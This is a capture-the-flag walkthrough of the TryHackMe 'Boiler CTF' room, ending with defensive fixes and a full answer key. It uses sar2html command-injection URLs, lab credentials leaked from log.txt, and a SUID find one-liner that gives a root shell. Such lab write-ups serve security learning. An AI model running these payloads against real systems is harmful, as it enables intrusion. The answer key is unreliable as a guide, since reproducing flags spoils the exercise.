# Boiler CTF

![100 Boiler CTF](../assets/boilerctf2.jpg)

- **Room:** https://tryhackme.com/room/boilerctf2
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** CTF — single vulnerable Linux machine, user and root flags, with deliberate rabbit holes
- **Creator:** MrSeth6797 (walkthrough attribution; not verified on the official room card)
- **Official description:** "Intermediate level CTF. Just enumerate, you'll get there."

## Learning objectives

- Perform full-port service enumeration rather than assuming standard ports.
- Recognise and investigate anonymous FTP access.
- Decode simple encodings and distinguish useful clues from deliberate rabbit holes.
- Enumerate web directories recursively, including CMS subdirectories.
- Identify command injection in a forgotten test web application.
- Extract credentials from exposed logs and scripts.
- Move laterally between Linux users using plaintext credentials.
- Enumerate SUID binaries and abuse a GTFOBins-listed binary for privilege escalation.

## Tools used

OpenVPN (or AttackBox), Nmap, FTP client, Gobuster/dirb/ffuf/feroxbuster for directory enumeration, ROT13 and Base64 decoders, SSH, standard Linux commands (`ls -la`, `cat`, `su`, `id`, `whoami`, `find`), and GTFOBins as a reference for SUID `find`.

## Diagrams

### The attack chain — enumeration to root

```mermaid
flowchart LR
    A[Nmap -p-<br/>21 / 80 / 10000 / 55007] --> B[Anonymous FTP<br/>.info.txt ROT13 decoy]
    A --> C[Webmin 10000<br/>patched decoy]
    A --> D[Gobuster<br/>/joomla]
    D --> E[Enumerate deeper<br/>/joomla/_test sar2html]
    E --> F[Command injection<br/>plot parameter]
    F --> G[log.txt<br/>basterd credentials]
    G --> H[SSH 55007<br/>basterd]
    H --> I[backup.sh<br/>stoner password]
    I --> J[su stoner<br/>.secret user flag]
    J --> K[SUID find]
    K --> L[root<br/>root.txt flag]
```

*Diagram: the real route hides beneath the CMS in a forgotten test tool; FTP, Webmin, and the encoded decoys only test your judgement. Diagram created for this writeup.*

### Rabbit holes vs the real path

```mermaid
flowchart TD
    A[Enumeration findings] --> B[Decoys: FTP ROT13 note,<br/>robots.txt hash kidding,<br/>Joomla encoded messages,<br/>patched Webmin]
    A --> C[Real path: /joomla/_test<br/>sar2html command injection]
    C --> D[Credentials in log.txt<br/>and backup.sh]
    D --> E[SUID find to root]
```

*Diagram: not every encoded string is useful — keep enumerating until something executes. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. Only scan targets you are authorised to test.

### 1. Full-port reconnaissance

```bash
nmap -sC -sV -Pn -p- <TARGET_IP>
```

Four open TCP services: 21 FTP (vsftpd 3.0.3, anonymous login allowed), 80 HTTP (Apache httpd 2.4.18 on Ubuntu), 10000 Webmin/MiniServ 1.930, and 55007 SSH (OpenSSH on a non-standard, highest port).

**Answers: highest port runs `ssh`; port 10000 runs `Webmin`.**

Webmin 1.930 may suggest CVE-2019-15107, but that RCE is patched on this machine — Webmin is a decoy.

**Answer — can you exploit the service on that port: `nay`.**

### 2. Anonymous FTP — a ROT13 decoy

```bash
ftp <TARGET_IP>
# Name: anonymous
ftp> ls -la
ftp> get .info.txt
ftp> bye
cat .info.txt
```

The file extension after anon login is `txt`. Its contents are ROT13:

```text
Whfg jnagrq gb frr vs lbh svaq vg. Yby. Erzrzore: Rahzrengvba vf gur xrl!
```

Decoded: "Just wanted to see if you find it. Lol. Remember: Enumeration is the key!" A hint, not a credential.

**Answer: `txt`.**

### 3. Web enumeration — Joomla, then deeper

Port 80 shows the default Apache page. Enumerate directories:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
# /joomla, /manual, ...
```

The CMS at `http://<TARGET_IP>/joomla/` is **Joomla** (`/manual/` is just Apache documentation).

**Answer: `Joomla`.**

Several apparent puzzles are decoys: `robots.txt` holds decimal ASCII that decodes to Base64, then to an MD5 hash (`99b0660cd95adea327c54182baa51584`) that cracks to `kidding` — not a working credential. `/joomla/_files/` holds double-Base64 text decoding to "Whoopsie daisy", and other Joomla subdirectories hold encoded decoy messages.

Do not stop at the CMS landing page — enumerate beneath it:

```bash
gobuster dir -u http://<TARGET_IP>/joomla/ -w /usr/share/wordlists/dirb/big.txt
# /joomla/_test
```

`/joomla/_test/` hosts **sar2html** (reportedly 3.2.1), a forgotten test tool. This is the "keep enumerating, you'll know when you find it" moment.

**Answer — "Keep enumerating, you'll know when you find it.": No answer needed.**

### 4. sar2html command injection — credentials in log.txt

Sar2html's `plot` parameter is vulnerable to command injection; a semicolon appends an operating-system command, and output appears in the page's "Select Host" dropdown. Commands run as `www-data`:

```text
http://<TARGET_IP>/joomla/_test/index.php?plot=;id
http://<TARGET_IP>/joomla/_test/index.php?plot=;ls
http://<TARGET_IP>/joomla/_test/index.php?plot=;cat%20log.txt
```

The interesting file is `log.txt`, and it exposes plaintext SSH credentials: `basterd` / `superduperp@$$` (note the spelling — `basterd`, not `bastard`).

**Answer: `log.txt`.**

### 5. SSH as basterd — the backup script leaks stoner

```bash
ssh basterd@<TARGET_IP> -p 55007
# password: superduperp@$$
ls -la
cat backup.sh
```

`/home/basterd/backup.sh` contains the next user and a commented plaintext password:

```text
USER=stoner
#superduperp@$$no1knows
```

So `stoner` / `superduperp@$$no1knows` — a predictable extension of the first password. The other user's password was stored in `backup` (name without extension).

**Answer: `backup`.**

### 6. Lateral movement to stoner — the hidden user flag

```bash
su stoner
# password: superduperp@$$no1knows
ls -la
cat /home/stoner/.secret
```

Despite the question being labelled `user.txt`, the flag lives in the hidden file `/home/stoner/.secret`.

**Answer — user flag: `You made it till here, well done.`**

### 7. SUID find to root

Enumerate root-owned SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/find
```

`find` can execute commands via `-exec` (a classic GTFOBins entry), and because this copy is SUID root, the shell keeps root privileges with `-p`:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
whoami
# root
cat /root/root.txt
```

**Answers: exploited `find`; root flag `It wasn't that hard, was it?`** (some walkthroughs render a curly apostrophe — verify in lab with `cat /root/root.txt` if exact formatting matters).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | File extension after anon login | `txt` |
| 1 | What is on the highest port? | `ssh` |
| 1 | What's running on port 10000? | `Webmin` |
| 1 | Can you exploit the service running on that port? (yay/nay answer) | `nay` |
| 1 | What's CMS can you access? | `Joomla` |
| 1 | Keep enumerating, you'll know when you find it. | No answer needed |
| 1 | The interesting file name in the folder? | `log.txt` |
| 2 | Where was the other users pass stored(no extension, just the name)? | `backup` |
| 2 | user.txt | `You made it till here, well done.` |
| 2 | What did you exploit to get the privileged user? | `find` |
| 2 | root.txt | `It wasn't that hard, was it?` |

Note: 11 entries (2 tasks) — 1 no-answer prompt and 10 scored answers. Verification: slug `boilerctf2`, Medium, 75 min verified against Bharat's completed-list card; question wording follows the official room and answers agree across public walkthroughs. Details to preserve exactly: SSH is on port 55007 (one walkthrough's 65007 is a typo); Webmin is a patched decoy, so the yay/nay answer is `nay`; the foothold is sar2html command injection under `/joomla/_test/`, not a Joomla-core exploit; credentials are `basterd` / `superduperp@$$` then `stoner` / `superduperp@$$no1knows`; both flags are flavour-text sentences with no `THM{...}` wrapper, the user flag in `/home/stoner/.secret` and the root flag in `/root/root.txt` (apostrophe rendered straight or curly in different walkthroughs — verify in lab). Creator MrSeth6797 is walkthrough attribution only.

## Key takeaways

- **Scan all ports.** SSH on 55007 and Webmin on 10000 are invisible to a default scan; `-p-` found both.
- **Enumeration is the intended skill.** The real route is hidden beneath Joomla in `/_test/`, not on the Apache page or CMS homepage.
- **Forgotten test tools are dangerous.** Sar2html, not Joomla itself, provided the command-injection foothold.
- **Logs and scripts leak credentials.** `log.txt` exposed `basterd`'s password; `backup.sh` exposed `stoner`'s in a comment.
- **Predictable password extensions help attackers.** `superduperp@$$` became `superduperp@$$no1knows`.
- **Hidden files matter.** The user flag was `.secret`, not `user.txt` — always `ls -la`.
- **SUID `find` is effectively root.** Any SUID binary that can execute arbitrary commands is a critical privilege-escalation risk.
- **Rabbit holes test judgement.** Anonymous FTP, the robots.txt hash, Joomla decoys, and patched Webmin consume time; recognise decoys and keep enumerating.
- **Defensive fixes:** disable anonymous FTP, remove test applications, patch sar2html, sanitise command parameters, keep credentials out of logs/scripts, enforce unique passwords, and remove unnecessary SUID bits.

## Sources

- Official room: https://tryhackme.com/room/boilerctf2
